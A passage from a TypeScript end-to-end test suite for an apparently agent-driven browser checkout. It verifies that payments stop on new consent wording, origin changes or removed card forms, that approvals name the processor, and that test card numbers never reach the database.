    expect(JSON.parse(authority?.outcome_json ?? '{}')).toEqual(outcome);
    expect(JSON.stringify(outcome)).toContain(stops[0].id);
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  /** The commit outcome when the processor changes its form right after a consent pass that found nothing to change. */
  async function commitWithChangeAfterPass(requestId: string, change: string): Promise<unknown> {
    const { number: pan, cvc } = LINK_TEST_CARD;
    const authorityId = await approveNestedCheckout(requestId);
    consentPassHook.afterQuietPass = async () => {
      await frameAt('authorize.net').evaluate(`(() => { ${change} })()`);
    };
    const outcome = await executeAuthorizedPurchase(await makeContext(`${requestId}-commit`), authorityId);
    expect(consentPassHook.afterQuietPass).toBeUndefined();
    await assertNoSecretInDb([pan, cvc]);
    return outcome;
  }

  async function expectPolicyStopWithoutPress(outcome: unknown): Promise<void> {
    expect(outcome).toMatchObject({ status: 'stopped', reason: 'consent_required', repeat_safe: true });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    const stops = await getDb().all<{ wording: string }>('SELECT wording FROM gws_ea_browser_consent_stops');
    expect(stops.map((stop) => stop.wording)).toEqual([PROCESSOR_POLICY]);
  }

  it('reads the wording a processor shows as it enables Pay just after a consent pass, and presses nothing', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    fixture.serve('https://accept.authorize.net/e2e/hosted', HELD_PROCESSOR_FORM);

    const outcome = await commitWithChangeAfterPass(
      'req-enabled-after-pass',
      `${SHOW_PROCESSOR_POLICY} document.getElementById('pay').disabled = false;`,
    );
    await expectPolicyStopWithoutPress(outcome);
  }, 45_000);

  it('reads the wording on a Pay button the processor replaces just after a consent pass, and presses nothing', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();

    const outcome = await commitWithChangeAfterPass(
      'req-replaced-after-pass',
      `${SHOW_PROCESSOR_POLICY}
      const pay = document.getElementById('pay');
      const fresh = pay.cloneNode(true);
      fresh.disabled = false;
      fresh.addEventListener('click', () => { window.__payClicks += 1; });
      pay.replaceWith(fresh);`,
    );
    await expectPolicyStopWithoutPress(outcome);
  }, 45_000);

  /** A region watch on the nested checkout's site, armed in this job with its one booking available. */
  async function armGalaWatch(): Promise<void> {
    const at = new Date().toISOString();
    await getDb().run(
      `INSERT INTO gws_ea_browser_watches(id,job_id,site,address,bounds_json,region_json,region_baseline,region_marked_at,status,created_at,updated_at,next_check_at)
       VALUES('gala-release',?,'events.example','https://events.example/e2e/checkout',?,'{}','Sold out',?,'armed',?,?,?)`,
      job.id,
      JSON.stringify({
        kind: 'region',
        site: 'events.example',
        venue: { id: 'gala', name: 'Spring Gala' },
        partySize: 1,
        windows: [{ start: '2099-01-01T00:00:00.000Z', end: '2099-01-02T00:00:00.000Z' }],
        financial: { freeOnly: false, currency: 'USD', maxTotalMinor: 5000, maxDueNowMinor: 5000 },
        until: '2099-01-03T00:00:00.000Z',
      }),
      at,
      at,
      at,
      at,
    );
    await getDb().run("INSERT INTO gws_ea_browser_watch_job_claims(job_id,state) VALUES(?,'available')", job.id);
  }
  const galaWatch = async (): Promise<unknown> => ({
    watch: await getDb().get('SELECT status FROM gws_ea_browser_watches WHERE id = ?', 'gala-release'),
    claim: await getDb().get('SELECT state, attempt_id FROM gws_ea_browser_watch_job_claims WHERE job_id = ?', job.id),
  });

  it("spends a region watch's one booking when the connector pays in the watch's job on its site", async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    await armGalaWatch();
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-watch');
    const committed = await executeAuthorizedPurchase(await makeContext('req-watch-commit'), authorityId);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'EVT-2772' });
    expect(await galaWatch()).toMatchObject({ watch: { status: 'booked' }, claim: { state: 'booked' } });
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it("leaves a region watch's booking unspent when the connector payment stops before its press", async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    await armGalaWatch();
    const { number: pan, cvc } = LINK_TEST_CARD;

    // No billing postal code: the processor keeps Pay disabled, so nothing is pressed.
    const authorityId = await approveNestedCheckout('req-watch-unpressed', 'card-approved-without-postal-code');
    const outcome = await executeAuthorizedPurchase(await makeContext('req-watch-unpressed-commit'), authorityId);
    expect(outcome).toMatchObject({ status: 'not_placed', reason: 'fill_failed' });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    expect(await galaWatch()).toEqual({ watch: { status: 'armed' }, claim: { state: 'available', attempt_id: null } });
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  /** After a refused commit: nothing was begun or pressed, and Link's approval was cancelled. */
  async function expectNothingPlaced(secrets: readonly string[]): Promise<void> {
    expect(readCliRecords().some((r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel')).toBe(true);
    expect(await getDb().get('SELECT COUNT(*) AS n FROM gws_ea_browser_purchase_attempts')).toEqual({ n: 0 });
    expect(await getDb().get('SELECT state FROM gws_ea_browser_payment_intents')).toEqual({ state: 'aborted' });
    await assertNoSecretInDb(secrets);
  }

  it('presses nothing if the checkout leaves the approved merchant during verification', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    fixture.serve('https://elsewhere.example/e2e/checkout', '<!doctype html><body><h1>Elsewhere</h1></body>');
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-left');
    const link = getBrowserPaymentProvider('link')!;
    const issue = vi.spyOn(link, 'issueCredential').mockResolvedValueOnce({
      ok: false,
      cause: 'card_not_issued',
      step: 'issue',
      retryable: true,
    });
    expect(await executeAuthorizedPurchase(await makeContext('req-left-issue'), authorityId)).toMatchObject({
      status: 'requires_action',
    });
    await gotoGuarded('https://elsewhere.example/e2e/checkout', 'req-left-away');
    vi.spyOn(link, 'pollAuthorization').mockResolvedValueOnce({ ok: true, status: 'approved' });
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), enqueuePurchaseCommit);
    expect(await executeAuthorizedPurchase(await makeContext('req-left-commit'), authorityId)).toEqual({
      status: 'checkout_lapsed',
      repeat_safe: true,
    });
    expect(issue).toHaveBeenCalledTimes(1);
    await expectNothingPlaced([pan, cvc]);
  }, 45_000);

  it('presses nothing once the approved press sits in a frame from another origin', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    fixture.serve('https://pay.elsewhere.example/e2e/hosted', NESTED_PROCESSOR_FORM);
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-origin');
    await frameAt('checkout-modal').evaluate(`new Promise((resolve) => {
      const frame = document.querySelector('iframe');
      frame.addEventListener('load', resolve, { once: true });
      frame.src = 'https://pay.elsewhere.example/e2e/hosted';
    })`);
    expect(await frameAt('pay.elsewhere.example').evaluate('document.getElementById("pay") !== null')).toBe(true);
    expect(await executeAuthorizedPurchase(await makeContext('req-origin-commit'), authorityId)).toEqual({
      status: 'checkout_lapsed',
      repeat_safe: true,
    });
    expect(await frameAt('pay.elsewhere.example').evaluate('window.__payClicks')).toBe(0);
    await expectNothingPlaced([pan, cvc]);
  }, 45_000);

  it('presses nothing once the approved card form leaves the checkout', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-surface');
    await frameAt('authorize.net').evaluate(`document.getElementById('cc').closest('label').remove()`);
    expect(await executeAuthorizedPurchase(await makeContext('req-surface-commit'), authorityId)).toEqual({
      status: 'checkout_lapsed',
      repeat_safe: true,
    });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    await expectNothingPlaced([pan, cvc]);
  }, 45_000);

  it('pays a processor-hosted checkout once the principal agrees to its policy, naming the processor on the approval', async () => {
    await enableConnectedLink();
    const { number: pan, cvc } = LINK_TEST_CARD;
    fixture.serve(
      'https://tickets.example/e2e/cart',
      '<!doctype html><body><h1>Your cart</h1><p>2 x Balcony seats</p></body>',
    );
    fixture.serve(
      'https://checkout.stripe.com/e2e/pay',
      `<!doctype html><body>
      <h1>Pay Ticket Hall</h1>
      <form id="pay-form" onsubmit="return false">
        <p>2 x Balcony seats</p>
        <p>Total due $30.00</p>
        <label>Email <input type="email" value="aya@example.test" /></label>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" placeholder="MM / YY" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <label>Name on card <input id="name" autocomplete="cc-name" /></label>
        <label><input id="policy" type="checkbox" /> I acknowledge the non-refundable cancellation policy</label>
        <button id="pay" type="button">Pay $30.00</button>
      </form>
      <div id="done"></div>
      <script>
        window.__payClicks = 0;
        document.getElementById('pay').addEventListener('click', () => {
          window.__payClicks += 1;
          if (document.getElementById('policy').checked)
            document.getElementById('done').innerHTML = '<h2>Thanks for your order</h2><p>Order #TH-3000</p>';
        });
      </script>
    </body>`,
    );
    // As the runtime prepares a job's page: it follows the top-level hop from the merchant to the processor's page.
    await prepareMerchantPage(page);
    await gotoGuarded('https://tickets.example/e2e/cart', 'req-hosted-cart');
    await gotoGuarded('https://checkout.stripe.com/e2e/pay', 'req-hosted-nav');
    const payRef = async (): Promise<ReturnType<typeof refIn>> =>
      refIn(await observePage(page, async () => undefined), 'Pay $30.00');
    const charge = { total: '30.00', currency: 'USD', items: ['2 x Balcony seats'] };

    // The organizer's policy needs the principal before Link is asked.
    expect(await purchase('req-hosted-1', await payRef(), charge)).toMatchObject({
      status: 'stopped',
      reason: 'consent_required',
    });
    expect(readCliRecords()).toHaveLength(0);
    const stop = await getDb().get<{ site: string; origin: string; wording: string }>(
      'SELECT site, origin, wording FROM gws_ea_browser_consent_stops',
    );
    if (!stop) throw new Error('expected a recorded consent stop');
    // As the principal's consent approval records it: on the site and frame origin its stop names.
    await recordConsentGrant(getDb(), { ...stop, approvalId: 'appr-hosted-policy', principalUserId: PRINCIPAL });

    writeControl({ linkScenario: 'card-approved' });
    expect(await purchase('req-hosted-2', await payRef(), charge)).toMatchObject({
      status: 'awaiting_external_approval',
      site: 'tickets.example',
    });
    const createArgs =
      readCliRecords().find((r) => r.args[0] === 'spend-request' && r.args[1] === 'create')?.args ?? [];
    // The approval names the page that takes the card, not only the merchant it was entered from.
    expect(createArgs).toEqual(
      expect.arrayContaining(['--merchant-name=tickets.example', '--merchant-url=https://checkout.stripe.com']),
    );
    expect(createArgs.find((arg) => arg.startsWith('--context='))).toContain('on tickets.example through stripe.com');
    const statusCard = JSON.parse(sentCards[0].content) as { title: string; question: string };
    expect(statusCard.title).toContain('tickets.example');
    expect(statusCard.question).toContain('through stripe.com');

    let authorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_queue, id) => {
      authorityId = id;
    });
    if (!authorityId) throw new Error('expected the approved payment to queue its commit');
    const committed = await executeAuthorizedPurchase(await makeContext('req-hosted-commit'), authorityId);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'TH-3000' });
    expect(await page.evaluate('window.__payClicks')).toBe(1);
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it('places nothing, and records no wording, when an agreement echoes the filled card number', async () => {
    await enableConnectedLink();
    const { number: pan, cvc } = LINK_TEST_CARD;
    const policy = 'I acknowledge the non-refundable cancellation policy';
    fixture.serve(
      'https://shop.example/e2e/echo-checkout',
      `<!doctype html><body>
      <form id="checkout" onsubmit="return false">
        <h2>Your order</h2>
        <p>Walnut cutting board x 1</p>
        <p>Order total $42.00</p>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" placeholder="MM / YY" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <label>Name on card <input id="name" autocomplete="cc-name" /></label>
        <label><input id="policy" type="checkbox" /> <span id="wording">${policy}</span></label>
        <button id="pay" type="button">Pay $42.00</button>
      </form>
      <script>
        window.__payClicks = 0;
        document.getElementById('cc').addEventListener('input', (event) => {
          document.getElementById('wording').textContent = '${policy} for card ' + event.target.value;
        });
        document.getElementById('pay').addEventListener('click', () => { window.__payClicks += 1; });
      </script>
    </body>`,
    );
    await gotoGuarded('https://shop.example/e2e/echo-checkout', 'req-echo-nav');
    const payRef = async (): Promise<ReturnType<typeof refIn>> =>
      refIn(await observePage(page, async () => undefined), 'Pay $42.00');
    const charge = { total: '42.00', currency: 'USD', items: ['Walnut cutting board x 1'] };

    expect(await purchase('req-echo-1', await payRef(), charge)).toMatchObject({ status: 'stopped' });
    const stop = await getDb().get<{ site: string; origin: string; wording: string }>(
      'SELECT site, origin, wording FROM gws_ea_browser_consent_stops',
    );
    if (!stop) throw new Error('expected a recorded consent stop');
    expect(stop.wording).toBe(policy);
    await recordConsentGrant(getDb(), { ...stop, approvalId: 'appr-echo-policy', principalUserId: PRINCIPAL });

    writeControl({ linkScenario: 'card-approved' });
    expect(await purchase('req-echo-2', await payRef(), charge)).toMatchObject({
      status: 'awaiting_external_approval',
    });
    let authorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_queue, id) => {
      authorityId = id;
    });
    if (!authorityId) throw new Error('expected the approved payment to queue its commit');

    const outcome = await executeAuthorizedPurchase(await makeContext('req-echo-commit'), authorityId);
    expect(outcome).toMatchObject({ status: 'not_placed', reason: 'consent_unsettled' });
    expect(JSON.stringify(outcome)).not.toContain(pan);
    expect(await page.evaluate('window.__payClicks')).toBe(0);
    expect(readCliRecords().some((r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel')).toBe(true);
    const stops = await getDb().all<{ wording: string }>('SELECT wording FROM gws_ea_browser_consent_stops');
    expect(stops).toEqual([{ wording: policy }]);
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it('completes host_card PURCHASE_APPROVAL flow end-to-end and settles an unconfirmed intent from the order email', async () => {
    const pan = '4532015112830366';
    const cvc = '6194';
    const createAuth = vi.fn(async () => ({
      ok: true as const,
      externalRequestId: 'hc_sr_1',
      status: 'approved' as const,
    }));
    const issueCred = vi.fn(async () => ({
      ok: true as const,
      credential: {
        kind: 'card' as const,
        pan,
        cvc,
        expMonth: 8,
        expYear: 2030,
      },
    }));
    const hostCardProvider: BrowserPaymentProvider = {
      id: 'corp-host-card',
      displayName: 'CorpCard',
      approvalMode: 'host_card',
      supportedInstruments: ['card'],
      steeringProtocols: [],
      isAvailable: async () => ({ available: true }),
      createAuthorization: createAuth,
      pollAuthorization: vi.fn(),
      issueCredential: issueCred,
      cancelAuthorization: vi.fn(async () => ({ ok: true as const, status: 'cancelled' as const })),
    };
    disposeProvider = registerBrowserPaymentProvider(hostCardProvider);

    fixture.serve(
      'https://shop.example/e2e/host-card',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Monitor Stand × 1</p>
        <p>Order total $35.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <button id="pay" type="button">Pay $35.00</button>
      </form>
      <div id="done"></div>
      <script>
        document.getElementById('pay').addEventListener('click', () => {
          const cc = document.getElementById('cc').value;
          if (cc.replace(/\\D/g, '').length === 16) {
            document.getElementById('done').innerHTML = '<h2>Order confirmed</h2><p>Order #HOSTCARD-771</p>';
          }
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/host-card', 'req-nav-hc');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $35.00');

    // Step 1: purchase creates PURCHASE_APPROVAL card and holds host_card intent in awaiting_approval (external_request_id = NULL).
    const first = await purchase('req-hc-1', payRef, { total: '35.00', currency: 'USD', items: ['Monitor Stand × 1'] });
    expect(first).toMatchObject({ status: 'awaiting_principal' });
    expect(createAuth).not.toHaveBeenCalled();
    const purchaseCard = JSON.parse(sentCards[0].content) as { question: string; pictures?: number };
    expect(purchaseCard.question).toContain('can’t be charged more than this total');
    expect(purchaseCard.question).toContain('Total due now: $35.00 (USD)');
    expect(purchaseCard.pictures).toBe(1);

    const approvalRow = await getDb().get<{ approval_id: string }>(
      'SELECT approval_id FROM pending_approvals WHERE action = ?',
      PURCHASE_APPROVAL,
    );
    expect(approvalRow?.approval_id).toBeTruthy();

    // Step 2: principal approves PURCHASE_APPROVAL card -> creates live authority & promotes intent to approved_ready.
    await handleApprovalsResponse({
      questionId: approvalRow!.approval_id,
      value: 'approve',
      userId: 'users/principal',
      channelType: 'gchat',
      platformId: 'spaces/dm-principal',
      threadId: null,
    });
    const liveAuthority = await new PurchaseAuthorityStore(getDb()).liveForJob(job.id);
    expect(liveAuthority?.payment_intent_id).toBeTruthy();

    // Step 3: executeAuthorizedPurchase runs createAuthorization (external_request_id === null) -> issueCredential -> fill -> commit!
    const committed = await executeAuthorizedPurchase(await makeContext('req-hc-commit'), liveAuthority!.id);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'HOSTCARD-771' });
    expect(createAuth).toHaveBeenCalledTimes(1);
    expect(issueCred).toHaveBeenCalledWith('hc_sr_1', 'card');
    expect((await new PaymentIntentStore(getDb()).get(liveAuthority!.payment_intent_id!))?.state).toBe('committed');

    // Step 4: an unconfirmed connector charge has no host-read contact email to bind a later confirmation page to it,
    // so it settles from the order email, and that recording settles the linked payment intent.
    await getDb().run(
      "UPDATE gws_ea_browser_payment_intents SET state = 'unconfirmed' WHERE id = ?",
      liveAuthority!.payment_intent_id!,
    );
    await getDb().run(
      'UPDATE gws_ea_browser_purchase_attempts SET resolution = NULL, resolution_source = NULL, evidence_json = NULL, reconciled_at = NULL, merchant_record_id = NULL, merchant_account = NULL, unconfirmed_at = ? WHERE id = ?',
      new Date().toISOString(),
      liveAuthority!.attempt_id,
    );
    await getDb().run("UPDATE gws_ea_browser_authorities SET state = 'unknown' WHERE id = ?", liveAuthority!.id);
    const reconciled = await reconcilePurchaseAttempt(
      liveAuthority!.attempt_id,
      page,
      new PurchaseAuthorityStore(getDb()),
      makeFakeQueue(),
    );
    expect(reconciled).toMatchObject({ status: 'inconclusive' });
    expect((await new PaymentIntentStore(getDb()).get(liveAuthority!.payment_intent_id!))?.state).toBe('unconfirmed');
    const { session: mainSession } = await resolveSession('main', 'dm-principal', null, 'agent-shared');
    const recorded = await recordPurchaseOutcome(
      { thread: job.thread_id, attempt_id: liveAuthority!.attempt_id, outcome: 'placed', source: 'email' },
      mainSession,
      () => makeFakeQueue(),
    );
    expect(recorded).toMatchObject({ status: 'recorded', outcome: 'placed' });
    expect((await new PaymentIntentStore(getDb()).get(liveAuthority!.payment_intent_id!))?.state).toBe('committed');
    await assertNoSecretInDb([pan, cvc]);
  }, 30_000);
});
